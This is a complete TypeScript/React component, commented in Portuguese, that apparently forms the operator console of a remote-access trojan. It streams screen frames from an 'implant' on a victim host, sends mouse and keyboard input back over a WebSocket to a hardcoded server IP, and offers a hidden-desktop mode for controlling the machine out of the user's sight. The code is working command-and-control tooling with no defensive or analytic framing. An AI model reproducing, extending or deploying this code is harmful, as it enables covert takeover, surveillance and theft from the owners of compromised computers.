import { useState, useEffect, useRef, useCallback } from "react";

/* VNC: recebe quadros 'F' (w,h,jpeg) via WebSocket binário, desenha no
 * canvas, envia mouse/teclado. Botões: conectar/desconectar. */

interface Props { hostId: number; hidden?: boolean }

export function VncView({ hostId, hidden = false }: Props) {
  const canvasRef = useRef<HTMLCanvasElement>(null);
  const wsRef = useRef<WebSocket | null>(null);
  const [connected, setConnected] = useState(false);
  const [frameCount, setFrameCount] = useState(0);
  const [status, setStatus] = useState("desconectado");
  const imgCache = useRef<HTMLImageElement>(new Image());
  const [scale, setScale] = useState(1);

  const draw = useCallback((w: number, h: number, url: string) => {
    const cv = canvasRef.current;
    if (!cv) return;
    if (cv.width !== w || cv.height !== h) {
      cv.width = w; cv.height = h;
    }
    const img = imgCache.current;
    img.onload = () => {
      const ctx = cv.getContext("2d");
      ctx?.drawImage(img, 0, 0);
    };
    img.src = url;
  }, []);

  const stop = useCallback(() => {
    wsRef.current?.close();
    wsRef.current = null;
    setConnected(false);
    setStatus("desconectado");
  }, []);

  const start = useCallback(async () => {
    const proto = location.protocol === "https:" ? "wss" : "ws";
    // 1. pede o VNC ao server (ativa o modo na próxima reconexão)
    try {
      const { api } = await import("@/api");
      await api.vncRequest(hostId, hidden);
    } catch { /* server responde na mesma */ }
    // 2. abre o WS (com retry: o implante pode reconectar em até 10s)
    const connect = () => {
      const ws = new WebSocket(
        `${proto}://5.161.160.115:8443/api/vnc/${hostId}`);
      ws.binaryType = "arraybuffer";
      wsRef.current = ws;
      ws.onopen = () => {
        console.info("[vnc] WS aberto");
        // troca o modo do canal (default vs desktop oculto)
        try { ws.send(JSON.stringify({ t: "mode", hidden })); } catch {}
        setConnected(true);
        setStatus(hidden ? "conectado (oculto)" : "conectado");
      };
      ws.onclose = () => {
        setConnected(false);
        setStatus("reconectando...");
        setTimeout(connect, 2000);
      };
      ws.onerror = () => setStatus("erro de conexão");
      ws.onmessage = (ev) => {
        if (!(ev.data instanceof ArrayBuffer)) {
          console.warn("[vnc] msg não-binária:", typeof ev.data);
          return;
        }
        const buf = new Uint8Array(ev.data);
        if (buf[0] !== 0x46 || buf.length < 13) {
          console.warn("[vnc] frame descartado: magic=", buf[0], "len=", buf.length);
          return;
        }
        const dv = new DataView(buf.buffer);
        const w = dv.getInt32(1);
        const h = dv.getInt32(5);
        const len = dv.getUint32(9);
        if (buf.length < 13 + len) return;
        const blob = new Blob([buf.slice(13, 13 + len)],
                              { type: "image/jpeg" });
        draw(w, h, URL.createObjectURL(blob));
        setFrameCount((c) => c + 1);
      };
    };
    connect();
  }, [hostId, draw]);

  useEffect(() => () => stop(), [stop]);

  const send = (buf: Uint8Array) => {
    wsRef.current?.send(buf.buffer.slice(buf.byteOffset,
                                         buf.byteOffset + buf.byteLength));
  };

  const toImplantCoords = (e: React.MouseEvent) => {
    const cv = canvasRef.current!;
    const rect = cv.getBoundingClientRect();
    const x = Math.round(((e.clientX - rect.left) / rect.width) * cv.width);
    const y = Math.round(((e.clientY - rect.top) / rect.height) * cv.height);
    return { x, y };
  };

  const mouse = (btn: number, fl: number) =>
    (e: React.MouseEvent) => {
      if (!connected) return;
      const { x, y } = toImplantCoords(e);
      const b = new Uint8Array(17);
      const dv = new DataView(b.buffer);
      b[0] = 0x4d; // M
      dv.setInt32(1, x); dv.setInt32(5, y);
      dv.setUint32(9, btn); dv.setUint32(13, fl);
      send(b);
    };

  const key = (down: boolean) => (e: React.KeyboardEvent) => {
    if (!connected) return;
    const b = new Uint8Array(6);
    const dv = new DataView(b.buffer);
    b[0] = 0x4b; // K
    dv.setUint16(1, e.keyCode);
    dv.setUint16(3, 0);
    b[5] = down ? 1 : 0;
    send(b);
  };

  return (
    <div className="flex flex-col h-full">
      <div className="flex items-center gap-2 p-2 border-b border-[var(--border)]">
        <button
          className="px-2 py-0.5 rounded bg-[var(--panel)] border border-[var(--border)]
                     hover:border-[var(--accent)] text-xs"
          onClick={connected ? stop : start}
        >
          {connected ? "desconectar" : "conectar VNC"}
        </button>
        <span className="text-xs text-[var(--muted)]">
            {status}{connected && ` | frames: ${frameCount}`}
          </span>
        <label className="text-xs text-[var(--muted)] ml-auto">
          escala
          <input type="range" min="0.3" max="1.5" step="0.05"
                 value={scale}
                 onChange={(e) => setScale(Number(e.target.value))}
                 className="ml-2 w-28 align-middle" />
        </label>
      </div>
      <div className="flex-1 overflow-auto bg-black flex items-center justify-center">
        <canvas
          ref={canvasRef}
          tabIndex={0}
          style={{ transform: `scale(${scale})`, transformOrigin: "center",
                   cursor: connected ? "crosshair" : "default" }}
          onMouseMove={mouse(0, 0)}
          onMouseDown={mouse(2, 0)}   /* MOUSEEVENTF_LEFTDOWN */
          onMouseUp={mouse(4, 0)}     /* MOUSEEVENTF_LEFTUP */
          onContextMenu={(e) => e.preventDefault()}
          onKeyDown={key(true)}
          onKeyUp={key(false)}
        />
      </div>
    </div>
  );
}
